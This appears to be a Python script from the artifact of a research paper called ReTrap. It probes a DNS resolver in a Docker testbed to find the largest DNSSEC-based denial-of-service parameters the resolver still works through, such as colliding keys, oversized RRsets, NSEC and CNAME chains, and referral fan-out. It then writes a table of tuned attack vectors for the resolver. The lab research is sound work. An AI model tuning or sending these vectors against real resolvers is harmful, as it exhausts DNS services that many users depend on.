#!/usr/bin/env python3
"""ReTrap artifact — attack-vector engineering (E1).

Probes the validation bounds of one resolver with parameterized queries
(``<id>.<atk_vec>-<dnssec_params>-<trap_type>.<zone>``, Sec. V-A of the paper)
and writes the baselines and ReTrap vectors derived from them to
``data/<resolver>/attack-vectors.tsv``, the table the experiments read.

For every parameter the probe keeps the largest setting the resolver still
completes: a valid answer for the vectors that resolve, a response for the two
vectors that end in a validation failure by design (NSECTrap, ReferralTrap).
A setting that fails is confirmed once from a clean resolver state, so that a
limit of the resolver and not its accumulated state is recorded.

Python 3.8+ standard library only; scripts/probe_vectors.sh runs this script.
"""

import argparse
from dataclasses import dataclass
from datetime import datetime
from pathlib import Path
import re
import secrets
import subprocess
import sys
import time
from typing import Callable, Optional

SCRIPT_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(SCRIPT_DIR))
import common

VECTOR_ORDER = [
    "rrsettrap", "nsectrap", "tagtrap", "cnametrap", "referraltrap",
    "delegationtrap", "worsttrap", "queryflood", "dnssecflood",
    "sigkeytrap", "hashkeytrap",
]

# Size of one TXT record of RRSetTrap. The archived runs used these values.
RECORD_SIZE = {"bind": 512, "unbound": 48, "knot": 48, "pdns": 144, "technitium": 512}

# The resolver is restarted after this many queries, or once the queries since
# the last restart are estimated to have made it fetch more than this many
# times (BIND refuses new fetches in a zone after 1000).
RESTART_EVERY = 8
RESTART_LOAD = 300

# Statuses that show the resolver processed a query whose expected outcome is
# a validation failure.
REPLY_STATUSES = {"NOERROR", "NXDOMAIN", "SERVFAIL"}


@dataclass(frozen=True)
class Spec:
    """One parameterized query."""
    domain: str
    qtype: str = "A"
    depth: int = 1
    # "answer": NOERROR with an answer; "negative": a validated NXDOMAIN;
    # "reply": NOERROR, NXDOMAIN or SERVFAIL; "delegated": the resolver asked
    # the correct name server of a referral for the target name
    rule: str = "answer"
    cost: int = 3          # estimated fetches, for the restart policy


@dataclass(frozen=True)
class Axis:
    """One parameter the probe varies, from its minimum up to its cap."""
    name: str
    cap: int
    spec: Callable[[int], Spec]
    minimum: int = 1
    # True if every setting has to be tried on a freshly restarted resolver:
    # a chain parameter is only meaningful from an empty cache, where the
    # resolver cannot reuse the keys and delegations of earlier queries.
    cold: bool = False


@dataclass
class Outcome:
    axis: str
    bound: Optional[int]    # largest viable value, None if none is viable
    blocked_at: Optional[int]  # smallest blocked value, None if none was blocked
    queries: int
    note: str = ""

    def describe(self):
        if self.bound is None:
            return f"not viable from {self.blocked_at}"
        if self.blocked_at is None:
            return f"no limit up to {self.bound}"
        return f"{self.bound} (blocked at {self.blocked_at})"


def make_axes(zone, record_size):
    def answer(domain, qtype="A", depth=1, cost=3):
        return Spec(domain, qtype, depth, "answer", cost)

    def reply(domain, qtype="A", depth=1, cost=3):
        return Spec(domain, qtype, depth, "reply", cost)

    def negative(domain, cost=3):
        return Spec(domain, "A", 1, "negative", cost)

    keytrap = f"keytrap.{zone}"
    # The caps of RRSetTrap and NSECTrap keep the synthesized response below the
    # 64 KB DNS message limit (about 520 bytes per TXT record, 535 per NSEC
    # record with its signatures); a larger setting is not a well-formed message.
    return [
        Axis("ksk", 256, lambda v: answer(f"atk-ksk{v}zsk0ds0sig0tk0-{keytrap}")),
        Axis("ds", 256, lambda v: answer(f"atk-ksk0zsk0ds{v}sig0tk0-{keytrap}")),
        Axis("rrsig", 64, lambda v: answer(f"atk-ksk0zsk0ds0sig{v}tk1-{keytrap}")),
        Axis("rr", min(512, 62000 // (record_size + 12)), lambda v: answer(
            f"n{v}s{record_size}-ksk0zsk0ds0sig1tk1-rrsettrap.{zone}", "TXT", cost=v)),
        Axis("nsec", 112, lambda v: negative(
            f"nsec{v}-ksk0zsk0ds0sig0tk1-nsectrap.{zone}", cost=v + 1)),
        Axis("cname", 64, lambda v: answer(
            f"cname{v}-ksk0zsk0ds0sig1tk1-cnametrap.{zone}", cost=v + 2), cold=True),
        # The bound of a referral is the number of name servers the resolver
        # works through: its last name server is the correct one, and a
        # resolver that stops after a fixed number of name servers never asks
        # it. Whether the query itself succeeds depends on the resolver's
        # validation limits (BIND allows one validation failure per fetch and
        # fails the query at every size).
        Axis("ns", 64, lambda v: Spec(
            f"ns{v}-ksk0zsk0ds0sig1tk1-referraltrap.{zone}", "A", 1, "delegated", 20),
            minimum=2),
        Axis("delegation", 64, lambda v: answer(
            f"atk-ksk0zsk0ds0sig1tk1-{keytrap}", depth=v, cost=v + 2), cold=True),
        Axis("tag_dnskey", 256, lambda v: answer(
            f"k{v}d1r0-ksk0zsk0ds0sig1tk1-tagtrap.{zone}")),
        Axis("tag_ds", 256, lambda v: answer(
            f"k1d{v}r0-ksk0zsk0ds0sig1tk1-tagtrap.{zone}")),
    ]


def nsec_fallback_axis(zone):
    """NSECTrap as the archived BIND runs used it: every record also carries an
    invalid signature. BIND then never validates the proof, so only a response
    can be required."""
    return Axis("nsec", 112, lambda v: Spec(
        f"nsec{v}-ksk0zsk0ds0sig1tk1-nsectrap.{zone}", "A", 1, "reply", v + 1))


def is_viable(spec, status, answers, delegated=False):
    if spec.rule == "delegated":
        return bool(delegated)
    if spec.rule == "reply":
        return status in REPLY_STATUSES
    if spec.rule == "negative":
        return status == "NXDOMAIN"
    return status == "NOERROR" and answers > 0


class Prober:
    """Sends probe queries from the client container and records how the resolver answers."""

    def __init__(self, cfg, timeout, trace):
        self.cfg = cfg
        self.timeout = timeout
        self.trace = trace
        self.count = 0
        self.load = 0

    def reset(self):
        common.restart_resolver(self.cfg, quiet=True)
        self.count = 0
        self.load = 0

    def ask(self, spec, label, cold=False):
        if cold or self.count >= RESTART_EVERY or self.load + spec.cost > RESTART_LOAD:
            self.reset()
        # A fresh first label per query: nothing is answered from the cache, and
        # the label never starts like an attack vector, which the authority
        # treats as a request for the plain record.
        match = re.match(r"ns(\d+)-", spec.domain)
        size = None
        if match:
            # Every name server of a referral has its own address: start as
            # many wrong ones as the probed size asks for.
            size = int(match.group(1))
            common.start_referral_servers(
                self.cfg, size,
                protocol=common.resolver_protocols(self.cfg.resolver, self.cfg.protocol)[0])
        name = "w." * (spec.depth - 1) + "p" + secrets.token_hex(6) + "." + spec.domain
        before = common.cpu_usage_usec()
        started = time.monotonic()
        # A referral makes the resolver work through its name servers, which
        # takes longer than a single validation round on a fresh resolver.
        timeout = max(self.timeout, 10) if size is not None else self.timeout
        res = common.run_cmd(
            ["docker", "exec", "poc-client", "dig", f"@{common.RESOLVER_IP}", name,
             spec.qtype, "+dnssec", f"+time={timeout}", "+tries=1"],
            check=False, timeout=timeout + 30,
        )
        seconds = time.monotonic() - started
        cpu = max(0.0, (common.cpu_usage_usec() - before) / 1_000_000.0)
        out = (res.stdout or "") + (res.stderr or "")
        status = re.search(r"status: ([A-Z]+)", out)
        answers = re.search(r"ANSWER: ([0-9]+)", out)
        status = status.group(1) if status else ""
        answers = int(answers.group(1)) if answers else 0
        self.count += 1
        self.load += spec.cost
        delegated = size is not None and common.correct_server_asked(name)
        asked = "" if size is None else f" correct server asked={'yes' if delegated else 'no'}"
        viable = is_viable(spec, status, answers, delegated)
        self.trace.append(
            f"{label}: {'ok' if viable else 'blocked'} status={status or 'no answer'} "
            f"answers={answers} {seconds:.2f}s cpu={cpu:.2f}s{asked}")
        return viable


def find_bound(prober, axis):
    """Largest value the resolver completes. Viability is assumed to be monotone:
    every value up to the bound is viable and every larger one is blocked."""
    results = {}

    def viable(value):
        if value not in results:
            ok = prober.ask(axis.spec(value), f"{axis.name}={value}", cold=axis.cold)
            if not ok and not axis.cold:
                # A limit must not be an artifact of the resolver's accumulated state.
                prober.reset()
                ok = prober.ask(axis.spec(value), f"{axis.name}={value} (confirmed)")
            results[value] = ok
        return results[value]

    low = high = None
    value = axis.minimum
    while True:
        if not viable(value):
            high = value
            break
        low = value
        if value >= axis.cap:
            break
        value = min(axis.cap, value * 2)
    if high is not None:
        lo = (low if low is not None else axis.minimum - 1) + 1
        hi = high - 1
        while lo <= hi:
            mid = (lo + hi) // 2
            if viable(mid):
                low = mid
                lo = mid + 1
            else:
                high = mid
                hi = mid - 1
    return Outcome(axis.name, low, high, len(results))


def shrink(values, minimums):
    """The given combination, then combinations with the largest parameter halved
    at a time, so that no parameter is given up before the others are reduced."""
    current = list(values)
    while True:
        yield tuple(current)
        if current == list(minimums):
            return
        largest = max((v for v, low in zip(current, minimums) if v > low), default=None)
        if largest is None:
            return
        index = next(i for i, (v, low) in enumerate(zip(current, minimums)) if v == largest and v > low)
        current[index] = max(minimums[index], current[index] // 2)


def worsttrap_vector(prober, zone, record_size, rr, ksk, ds, max_depth):
    """RRSetTrap and the colliding keys at their bounds, with the deepest
    delegation chain the resolver still completes. Deeper chains are assumed
    to be blocked once one is."""
    def spec(depth):
        return Spec(f"n{rr}s{record_size}-ksk{ksk}zsk0ds{ds}sig1tk0-rrsettrap.{zone}",
                    "TXT", depth, "answer")

    def viable(depth):
        # Every depth is tried on a freshly restarted resolver, like the
        # chain parameters it combines.
        return prober.ask(spec(depth), f"worsttrap depth {depth}", cold=True)

    if viable(max_depth):
        return spec(max_depth), f"n{rr} ksk{ksk} ds{ds} depth {max_depth}"
    if not viable(1):
        return None, None
    low, high = 1, max_depth - 1
    while low < high:
        mid = (low + high + 1) // 2
        if viable(mid):
            low = mid
        else:
            high = mid - 1
    return spec(low), f"n{rr} ksk{ksk} ds{ds} depth {low}"


def first_viable(prober, label, candidates):
    """First candidate the resolver completes, or (None, None)."""
    for index, (spec, text) in enumerate(candidates):
        ok = prober.ask(spec, label if index == 0 else f"{label} (reduced)")
        if ok:
            return spec, text
        prober.reset()
    return None, None


def build_vectors(prober, zone, record_size, bounds, axes):
    """The vector table for the probed bounds, with every combined vector verified."""
    def value(name, fallback):
        return bounds[name].bound if bounds[name].bound is not None else fallback

    ksk, ds = value("ksk", 0), value("ds", 0)
    rr, delegation = value("rr", 1), value("delegation", 1)
    rows, notes = {}, []

    def put(vector, spec, text=""):
        rows[vector] = (spec.domain, spec.qtype, spec.depth, "yes" if vector == "referraltrap" else "no")
        if text:
            notes.append(f"{vector}: {text}")

    def answer(domain, qtype="A", depth=1):
        return Spec(domain, qtype, depth, "answer")

    def reply(domain):
        return Spec(domain, "A", 1, "reply")

    put("rrsettrap", answer(f"n{rr}s{record_size}-ksk0zsk0ds0sig1tk1-rrsettrap.{zone}", "TXT"))
    put("nsectrap", axes["nsec"].spec(value("nsec", 1)))
    put("cnametrap", answer(f"cname{value('cname', 1)}-ksk0zsk0ds0sig1tk1-cnametrap.{zone}"))
    put("referraltrap", answer(f"ns{value('ns', 2)}-ksk0zsk0ds0sig1tk1-referraltrap.{zone}"))
    put("delegationtrap", answer(f"atk-ksk0zsk0ds0sig1tk1-keytrap.{zone}", depth=delegation))

    tag_k, tag_d = value("tag_dnskey", 1), value("tag_ds", 1)
    spec, text = first_viable(prober, "tagtrap", [
        (answer(f"k{k}d{d}r0-ksk0zsk0ds0sig1tk1-tagtrap.{zone}"), f"k{k}d{d}")
        for k, d in shrink((tag_k, tag_d), (1, 1))])
    if spec:
        put("tagtrap", spec, f"verified with {text}")

    spec, text = first_viable(prober, "hashkeytrap", [
        (answer(f"atk-ksk{k}zsk0ds{d}sig0tk0-keytrap.{zone}"), f"ksk{k} ds{d}")
        for k, d in shrink((ksk, ds), (0, 0))])
    if spec:
        put("hashkeytrap", spec, f"verified with {text}")
    else:
        notes.append("hashkeytrap: no viable combination of colliding KSKs and DS records")

    spec, text = worsttrap_vector(prober, zone, record_size, rr, ksk, ds, delegation)
    if spec:
        put("worsttrap", spec, f"verified with {text}")
    else:
        notes.append("worsttrap: no viable combination of RRSetTrap and colliding keys")

    rrsig = bounds["rrsig"].bound
    if rrsig is not None:
        put("sigkeytrap", answer(f"atk-ksk0zsk0ds0sig{rrsig}tk1-keytrap.{zone}"))
    else:
        notes.append("sigkeytrap: the resolver rejects even one colliding invalid signature")

    for vector, domain in (("queryflood", "flood.txt"), ("dnssecflood", f"dnssec.{zone}")):
        spec = answer(domain)
        if prober.ask(spec, vector):
            put(vector, spec)
        else:
            notes.append(f"{vector}: the resolver does not resolve {domain}")
    return rows, notes


def write_table(path, resolver, rows, header):
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8", newline="\n") as handle:
        for line in header:
            handle.write(f"# {line}\n" if line else "#\n")
        handle.write("\n")
        for vector in VECTOR_ORDER:
            if vector in rows:
                domain, qtype, depth, nsbad = rows[vector]
                handle.write("\t".join((resolver, vector, domain, qtype, str(depth), nsbad)) + "\n")


def table_header(resolver, version, protocol, timeout, outcomes, notes, trace):
    lines = [
        f"Attack vectors for {common.RESOLVER_NAME[resolver]} {version}, "
        "written by scripts/probe_vectors.py (E1).",
        "",
        "Columns (tab separated):",
        "  resolver  vector  domain  qtype  depth  ns_bad",
        "",
        "  domain  second-level domain sent by the attacker; the attack parameters",
        "          are encoded in its labels as",
        "          <attack_vector>-<dnssec_vector>-<trap_type>",
        "  qtype   query type the attacker sends (TXT for the RRSet-based vectors)",
        "  depth   number of labels xeval prepends to the query name",
        "          (the delegation chain length)",
        "  ns_bad  \"yes\" if the second malicious server (10.10.3.3) is needed",
        "",
        f"Probed on {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} (protocol {protocol}, "
        f"{len(trace)} queries, {timeout} s per query).",
        "Bounds, the largest setting the resolver still worked through:",
    ]
    lines += [f"  {outcome.axis:<12} {outcome.describe()}" for outcome in outcomes]
    lines += [
        "",
        "The NSEC bound requires a validated proof of non-existence (NXDOMAIN).",
        "The NS bound is the number of name servers of a referral that the",
        "resolver works through: the last one is correct and the others answer",
        "with invalid signatures, so the resolver has to reach the last one;",
        "whether the query itself succeeds depends on the resolver's validation",
        "limits.",
        "A blocked setting was confirmed once from a clean resolver state. The",
        "CNAME, delegation and WorstTrap depths are tried on a freshly restarted",
        "resolver, because a chain is only meaningful from an empty cache.",
    ]
    lines += [f"  {outcome.axis}: {outcome.note}" for outcome in outcomes if outcome.note]
    if notes:
        lines += ["", "Vector checks:"] + [f"  {note}" for note in notes]
    lines += ["", "Probe trace (one query per line):"] + [f"  {entry}" for entry in trace]
    return lines


def build_parser(cfg):
    parser = argparse.ArgumentParser(
        prog="python3 scripts/probe_vectors.py",
        description="Probe a resolver's validation bounds and write its attack-vector table (E1).",
    )
    parser.add_argument("--resolver", default=cfg.resolver,
                        help="bind (default), unbound, knot, pdns, technitium")
    parser.add_argument("--protocol", default=cfg.protocol,
                        help="udp (default) or tcp")
    parser.add_argument("--build", action="store_true",
                        help="rebuild the images from source, even if they are present")
    parser.add_argument("--no-build", action="store_true",
                        help="use the images that are already present")
    parser.add_argument("--skip-selfcheck", action="store_true",
                        help="do not run the self-checks before the probe")
    parser.add_argument("--output", metavar="PATH",
                        help="where to write the table (default: data/<resolver>/attack-vectors.tsv)")
    parser.add_argument("--timeout", type=int, default=5,
                        help="seconds a query may take before it counts as blocked (default: 5)")
    parser.add_argument("--record-size", type=int,
                        help="bytes per TXT record of RRSetTrap (default: the archived value)")
    parser.add_argument("--zone",
                        help="zone of the malicious authority to probe (default: test, trap for Knot)")
    return parser


def main(argv=None):
    cfg = common.TestbedConfig.from_env()
    args = build_parser(cfg).parse_args(argv)
    cfg.resolver = args.resolver
    cfg.protocol = args.protocol
    cfg.force_build = args.build
    cfg.no_build = args.no_build

    try:
        common.select_resolver(cfg.resolver)
        protocol = common.resolver_protocols(cfg.resolver, cfg.protocol)[0]
        zone = args.zone or ("trap" if cfg.resolver == "knot" else "test")
        record_size = args.record_size or RECORD_SIZE.get(
            cfg.resolver, 48 if protocol == "udp" else 512)
        output = Path(args.output) if args.output else common.vector_table(cfg.resolver)

        common.log("=========================================")
        common.log(f"  ReTrap artifact — attack-vector engineering: {common.RESOLVER_NAME[cfg.resolver]}")
        common.log("=========================================")
        common.log(f"  Zone: {zone}; protocol: {protocol}; record size: {record_size} bytes")
        common.log(f"  Table: {output}")
        print("")

        common.start_testbed(cfg)
        if common.resolver_needs_root(cfg.resolver):
            common.start_root_authority()
        common.wait_for_resolver(cfg)
        version = common.detect_version(cfg)
        common.restart_resolver(cfg)
        common.log(f"Detected resolver version: {version}")
        common.start_malicious_authority(cfg, "parent", "poc-malicious-authority", common.MAL_AUTH_IP, protocol)
        if not args.skip_selfcheck:
            common.selfcheck(cfg)

        trace = []
        prober = Prober(cfg, args.timeout, trace)
        bounds, outcomes, axes = {}, [], {}
        print(f"{'PARAMETER':<12} {'BOUND':<28} QUERIES")
        for axis in make_axes(zone, record_size):
            prober.reset()
            outcome = find_bound(prober, axis)
            if outcome.bound is None and axis.name == "nsec":
                axis = nsec_fallback_axis(zone)
                prober.reset()
                outcome = find_bound(prober, axis)
                outcome.note = ("the resolver does not validate the NSEC proof with one signature "
                                "per record; probed with an invalid signature per record, judged "
                                "by response only")
            bounds[axis.name] = outcome
            outcomes.append(outcome)
            axes[axis.name] = axis
            print(f"{outcome.axis:<12} {outcome.describe():<28} {outcome.queries}", flush=True)
        print("")

        rows, notes = build_vectors(prober, zone, record_size, bounds, axes)
        header = table_header(cfg.resolver, version, protocol, args.timeout, outcomes, notes, trace)
        write_table(output, cfg.resolver, rows, header)
        for note in notes:
            common.log(note)
        common.log(f"Wrote {len(rows)} vectors to {output}")
        common.stop_malicious_authority()
        return 0
    except KeyboardInterrupt:
        common.log("Interrupted. Cleaning up...")
        common.stop_malicious_authority()
        return 130
    except (common.ScriptError, OSError, subprocess.SubprocessError) as exc:
        common.err(str(exc))
        return 1


if __name__ == "__main__":
    sys.exit(main())
